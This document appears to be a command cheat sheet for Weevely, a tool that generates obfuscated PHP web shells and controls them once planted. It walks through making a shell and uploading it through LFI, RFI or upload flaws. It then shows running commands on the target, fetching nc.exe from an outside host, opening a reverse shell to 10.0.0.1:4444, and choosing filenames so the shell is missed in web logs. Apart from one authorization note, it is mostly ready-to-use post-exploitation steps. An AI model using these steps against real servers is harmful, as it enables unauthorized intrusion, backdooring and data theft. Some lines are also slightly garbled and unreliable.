# Introduction

+ Weevely is a stealth, telnet-like web shell generator and handler written in Python and PHP.
+ The generated PHP payload is small, obfuscated, and evades detection as it communicates over HTTP.
+ Once connected, dozens of modules are available: bruteforce, SQL console, file browsing, shell spawning.
+ Ideal for post-exploitation on PHP web servers, uploaded via LFI, RFI, or file upload flaws.

# Commands

1. **Generate a web shell with a password:**
```bash
$ weevely generate mypassword shell.php
```
+ Upload shell.php to the target web server (e.g., via upload form or LFI).

2. **Connect to the uploaded shell from your machine:**
```bash
$ weevely http://target.com/uploads/shell.php mypassword
```

3. **Run system commands inside the session:**
```bash
> whoami
> ls /var/www/html
```

4. **Load a module to perform a specific action:**
```bash
> :file_download http://10.0.0.5/nc.exe /tmp/nc.exe
> :sql_console -u root -p pass
> :system_procs
```
+ Type `:help` or use TAB completion to list all available modules.

5. **Reconnect and check for backdoor persistence backdoor options:**
```bash
> :backdoor_reverse -shell bash -l 10.0.0.1 -p 4444
```

## Options

+ `generate` subcommand builds the PHP payload; third arg is the output filename.
+ Connection is made via `weevely <URL> <password>`; channel auto-splits across many small requests.
+ Modules are namespaced like `:file_*`, `:audit_*`, `:bruteforce_*`, `:system_*`.
+ HTTP channel supports proxies, custom user agents, and custom cookies for stealth.

## Notes

+ Authorization: only deploy Weevely on systems you are authorized to test.
+ Kali install: `apt install weevely` (or `apt install weevely3` on older repos).
+ Arch: `yay -S weevely` from AUR, or `pip install weevely3` in a venv.
+ If a PHP module function is disabled on the server (`system`, `exec`), weevely falls back to alternatives.
+ Weevely generates stubs supporting many 256-bit cipher variants — check ` :help` for channel options.
+ Use a short random-looking filename to avoid obvious shell names landing in web logs.
